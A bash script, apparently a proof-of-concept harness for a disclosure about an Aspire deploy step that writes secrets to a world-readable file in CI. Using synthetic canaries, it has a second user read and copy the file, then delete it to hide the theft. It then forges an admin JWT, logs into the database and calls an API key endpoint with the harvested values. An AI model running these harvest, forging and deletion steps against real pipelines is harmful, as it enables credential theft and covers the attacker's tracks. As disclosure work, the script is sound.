#!/usr/bin/env bash
# cell-w23 ROUND-3 additive arms on top of the v23 chain (inert; synthetic canaries only).
# NEW AXES: (1) CI deploy-pipeline artifact/cache hop with per-hop receipts, (2) attacker anti-forensics
# (shared-writable CI workspace: harvest then delete the only copy), (3) post-fix residual compromise
# (product-fix-equivalent owner-only creation does NOT revoke harvested credentials / evict workloads /
# clear attacker rows), (4) scale: one deploy artifact carries N resolved secret parameters.
# Runs after chain.sh on the same runner: cluster, services, backdoor workload and attacker rows already exist.
set -u
VER="${VER:-17.0.1}"; CLUSTER="${CLUSTER:-w23a}"; CELL="${CELL:-/tmp/w23}"
TAG="$(printf '%s' "$VER" | tr -c 'a-zA-Z0-9' '_')"
W="$CELL/$TAG-$CLUSTER"
WS="${GITHUB_WORKSPACE:?GITHUB_WORKSPACE is required for the CI-pipeline hop}"
source v23r3/lib.sh

CANARY_DB="${CANARY_DB:?}"; CANARY_JWT="${CANARY_JWT:?}"; CANARY_API="${CANARY_API:?}"
S1="${SCALE_DBPASS:-}"; S2="${SCALE_JWT:-}"; S3="${SCALE_API:-}"; S4="${SCALE_REDIS:-}"
S5="${SCALE_SMTP:-}"; S6="${SCALE_STRIPE:-}"; S7="${SCALE_STORAGE:-}"; S8="${SCALE_OAUTH:-}"
export KUBECONFIG="$HOME/.kube/config"
F="$W/proj/aspire-output/values.k8s.yaml"

echo "=== R3: preconditions - base chain artifacts from the same runner ==="
echo "R3_ARTIFACT_BASE_PATH_PRESENT=$([ -f "$F" ] && echo yes || echo no)"
if [ ! -f "$F" ]; then echo "R3_ABORT_BASE_CHAIN_MISSING=yes"; exit 0; fi
echo "R3_BASE_OVERRIDE_MODE=$(stat -c '%a' "$F")"
echo "R3_BASE_OVERRIDE_SHA256=$(sha256sum "$F" | cut -d' ' -f1)"
NODEIP="$(node_ip)"; echo "R3_NODE_IP=$NODEIP"
API_INFO="$(expose_service 8080 | tail -1)"; APISVC="${API_INFO%% *}"; APINP="${API_INFO##* }"
DB_INFO="$(expose_service 5432 | tail -1)"; DBSVC="${DB_INFO%% *}"; DBNP="${DB_INFO##* }"
APIPORT="$APINP"; DBPORT="$DBNP"; DBHOST="$NODEIP"
EDGE_NP="$(kubectl get svc edge-svc -o jsonpath='{.spec.ports[0].nodePort}' 2>/dev/null)"
EDGE_URL="http://$NODEIP:$EDGE_NP"
echo "R3_EDGE_URL=$EDGE_URL R3_DB=$DBHOST:$DBPORT"
for i in 1 2 3 4 5 6 7 8 9 10; do
  C="$(curl -s -o /dev/null -w '%{http_code}' --max-time 5 "$EDGE_URL/healthz" 2>/dev/null)"
  [ "$C" = "200" ] && break; sleep 3
done
echo "R3_EDGE_HEALTH_HTTP=$C"
psql_leak() { local db="$1"; shift; PGPASSWORD="$CANARY_DB" psql "host=$DBHOST port=$DBPORT user=app dbname=$db connect_timeout=10" "$@"; }

echo "=== R3.1: CI deploy-pipeline shape - product deploy inside a CI workspace, default umask ==="
CIROOT="$WS/w23-artifact"; CIOUT="$CIROOT/ci-output"
rm -rf "$CIROOT"; mkdir -p "$CIROOT"
( umask 0022; run_product "$W/proj" "$CIOUT" publish deploy "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/r3-ci-deploy.log" 2>&1 )
echo "R3_CI_DEPLOY_EXIT=$?"
grep -E "Aspire AppHost version|Helm release|helm |Successfully" "$W/r3-ci-deploy.log" | head -4
FCI="$CIOUT/values.k8s.yaml"
if [ -f "$FCI" ]; then
  echo "R3_CI_OVERRIDE_MODE=$(stat -c '%a' "$FCI")"
  echo "R3_CI_OVERRIDE_SIZE=$(stat -c '%s' "$FCI")"
  echo "R3_CI_OVERRIDE_SHA256=$(sha256sum "$FCI" | cut -d' ' -f1)"
  stat -c 'R3_CI_OUTPUT_DIR_MODE=%a' "$CIOUT"
  echo "R3_CI_CANARY_DB=$([ "$(grep -c "$CANARY_DB" "$FCI")" -gt 0 ] && echo yes || echo no)"
  echo "R3_CI_CANARY_JWT=$([ "$(grep -c "$CANARY_JWT" "$FCI")" -gt 0 ] && echo yes || echo no)"
  echo "R3_CI_CANARY_API=$([ "$(grep -c "$CANARY_API" "$FCI")" -gt 0 ] && echo yes || echo no)"
  if sudo -u w23sec test -r "$FCI"; then echo "R3_CI_SECOND_UID_READABLE=yes"; else echo "R3_CI_SECOND_UID_READABLE=no"; fi
  sudo -u w23sec cat "$FCI" > "$W/r3-ci-second-uid-copy.txt" 2>/dev/null
  echo "R3_CI_SECOND_UID_CANARY_LINES=$(grep -cE 'CELL-W23' "$W/r3-ci-second-uid-copy.txt" 2>/dev/null)"
  echo "R3_CI_ARTIFACT_FILE_COUNT=$(find "$CIOUT" -type f | wc -l)"
else
  echo "R3_CI_OVERRIDE_ABSENT=yes"
fi
echo "R3_CI_WORKFLOW_ARTIFACT_PATH=$CIOUT"

echo "=== R3.2: anti-forensics - attacker in a shared group-writable CI workspace harvests then deletes the only local copy ==="
sudo groupadd -f w23ci >/dev/null 2>&1 || true
sudo usermod -aG w23ci w23sec >/dev/null 2>&1 || true
SH="$WS/w23-shared-out"; rm -rf "$SH"; mkdir -p "$SH"; chgrp w23ci "$SH"; chmod 2775 "$SH"
echo "R3_SHARED_DIR_MODE=$(stat -c '%a' "$SH") R3_SHARED_DIR_GROUP=$(stat -c '%G' "$SH")"
echo "R3_ATTACKER_GROUPS=$(sudo -u w23sec id -Gn | tr ' ' ',')"
( umask 0022; run_product "$W/proj" "$SH" publish deploy "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/r3-shared-deploy.log" 2>&1 )
echo "R3_SHARED_DEPLOY_EXIT=$?"
FSH="$SH/values.k8s.yaml"
if [ -f "$FSH" ]; then
  echo "R3_SHARED_OVERRIDE_MODE=$(stat -c '%a' "$FSH")"
  echo "R3_SHARED_OVERRIDE_SHA256=$(sha256sum "$FSH" | cut -d' ' -f1)"
  if sudo -u w23sec test -r "$FSH"; then echo "R3_SHARED_SECOND_UID_READABLE=yes"; else echo "R3_SHARED_SECOND_UID_READABLE=no"; fi
  sudo -u w23sec cp "$FSH" "$W/r3-attacker-stolen-values.yaml" 2>/dev/null
  echo "R3_ATTACKER_STOLEN_SHA256=$(sha256sum "$W/r3-attacker-stolen-values.yaml" 2>/dev/null | cut -d' ' -f1)"
  sudo -u w23sec rm -f "$FSH" >/dev/null 2>&1; echo "R3_ATTACKER_DELETE_EXIT=$?"
  if [ -f "$FSH" ]; then echo "R3_AF_ARTIFACT_PRESENT_AFTER_ATTACKER=yes"; else echo "R3_AF_ARTIFACT_PRESENT_AFTER_ATTACKER=no"; fi
else
  echo "R3_SHARED_OVERRIDE_ABSENT=yes"
fi
echo "R3_AF_VICTIM_FORENSIC_ARTIFACT_PRESENT=$([ -f "$FSH" ] && echo yes || echo no)"
echo "R3_AF_DEPLOY_SUCCEEDED_AND_ARTIFACT_GONE=$([ "$(stat -c '%a' "$SH" 2>/dev/null)" = "2775" ] && [ ! -f "$FSH" ] && echo yes || echo no)"
echo "R3_AF_BACKDOOR_DEPLOY_EXISTS=$(kubectl get deploy w23-backdoor -o name 2>/dev/null | wc -l)"
echo "R3_AF_DB_TENANT_A_ROWS=$(psql_leak appdb -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"

echo "=== R3.3: post-fix residual - owner-only creation (0600/0700) stops new reads but remediates nothing ==="
FIXD="$WS/w23-fixart"; rm -rf "$FIXD"
( umask 077; run_product "$W/proj" "$FIXD" publish deploy "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/r3-fix-deploy.log" 2>&1 )
echo "R3_FIX_DEPLOY_EXIT=$?"
FFIX="$FIXD/values.k8s.yaml"
echo "R3_FIX_OVERRIDE_MODE=$(stat -c '%a' "$FFIX" 2>/dev/null)"
echo "R3_FIX_DIR_MODE=$(stat -c '%a' "$FIXD" 2>/dev/null)"
if sudo -u w23sec test -r "$FFIX" 2>/dev/null; then echo "R3_FIX_SECOND_UID_READABLE=yes"; else echo "R3_FIX_SECOND_UID_READABLE=no"; fi
OLD_TOKEN="$(forge_token "$CANARY_JWT" admin tenant-a)"
echo "R3_POSTFIX_HARVESTED_TOKEN_HTTP=$(curl -s -o "$W/r3-postfix-admin.json" -w '%{http_code}' --max-time 10 -H "Authorization: Bearer $OLD_TOKEN" "$EDGE_URL/api/admin/data")"
echo "R3_POSTFIX_HARVESTED_TOKEN_BODY=$(head -c 220 "$W/r3-postfix-admin.json" 2>/dev/null)"
if psql_leak appdb -tAc 'SELECT 1' >/dev/null 2>&1; then echo "R3_POSTFIX_HARVESTED_DB_AUTH_EXIT=0"; else echo "R3_POSTFIX_HARVESTED_DB_AUTH_EXIT=1"; fi
echo "R3_POSTFIX_TENANT_A_ROWS=$(psql_leak appdb -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
echo "R3_POSTFIX_TENANT_B_ROWS=$(psql_leak tenant_b -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
echo "R3_POSTFIX_BACKDOOR_DEPLOY_EXISTS=$(kubectl get deploy w23-backdoor -o name 2>/dev/null | wc -l)"
echo "R3_POSTFIX_BACKDOOR_PODS=$(kubectl get pods -l app=w23-backdoor --no-headers 2>/dev/null | wc -l)"
echo "R3_POSTFIX_HARVESTED_APIKEY_AUTOMATION_HTTP=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 -H "X-Api-Key: $CANARY_API" "$EDGE_URL/api/automation/deploy")"

echo "=== R3.4: scale - one deploy artifact carries N resolved secret parameters (8-parameter AppHost) ==="
PD="$W/proj-scale"; rm -rf "$PD"; mkdir -p "$PD"
sed -e "s/@VER@/17.0.1/g" -e "s/@KVER@/17.0.1/g" v23r3/apphost.csproj.template > "$PD/apphost.csproj"
cp v23r3/Program-scale.cs "$PD/Program.cs"
( cd "$PD" && dotnet build apphost.csproj -v minimal > build.log 2>&1 ); echo "R3_SCALE_BUILD_EXIT=$?"
SCALEOUT="$WS/w23-scale-out"; rm -rf "$SCALEOUT"
( cd "$PD" && umask 0022 && env Parameters__dbpassword="$S1" Parameters__jwtsigningkey="$S2" \
    Parameters__apikey="$S3" Parameters__redispassword="$S4" Parameters__smtppassword="$S5" \
    Parameters__stripekey="$S6" Parameters__storagekey="$S7" Parameters__oauthclientsecret="$S8" \
    dotnet exec bin/Debug/net10.0/apphost.dll --operation publish --step prepare-k8s --output-path "$SCALEOUT" --yes > "$W/r3-scale-prepare.log" 2>&1 )
echo "R3_SCALE_PREPARE_EXIT=$?"
FS="$SCALEOUT/values.k8s.yaml"
if [ -f "$FS" ]; then
  echo "R3_SCALE_OVERRIDE_MODE=$(stat -c '%a' "$FS")"
  echo "R3_SCALE_OVERRIDE_SIZE=$(stat -c '%s' "$FS")"
  echo "R3_SCALE_SECRET_VALUE_LINES=$(grep -cE 'CELL-W23S' "$FS")"
  echo "R3_SCALE_DISTINCT_SECRETS_HELD=$(grep -oE 'CELL-W23S-[A-Z]+-[0-9a-f]+' "$FS" | sort -u | wc -l)"
  echo "R3_SCALE_SECRET_KEYS=$(grep -oE '^[a-z]+:' "$FS" | tr '\n' ',' )"
  if sudo -u w23sec test -r "$FS"; then echo "R3_SCALE_SECOND_UID_READABLE=yes"; else echo "R3_SCALE_SECOND_UID_READABLE=no"; fi
  sudo -u w23sec cat "$FS" > "$W/r3-scale-second-uid-copy.txt" 2>/dev/null
  echo "R3_SCALE_SECOND_UID_SECRETS=$(grep -oE 'CELL-W23S-[A-Z]+-[0-9a-f]+' "$W/r3-scale-second-uid-copy.txt" | sort -u | wc -l)"
  echo "R3_SCALE_HARVEST_READ_MS=$( { /usr/bin/time -f '%e' sudo -u w23sec cat "$FS" > /dev/null; } 2>&1 | tail -1 )"
else
  echo "R3_SCALE_OVERRIDE_ABSENT=yes"
fi
echo "R3_DONE version=$VER cluster=$CLUSTER"
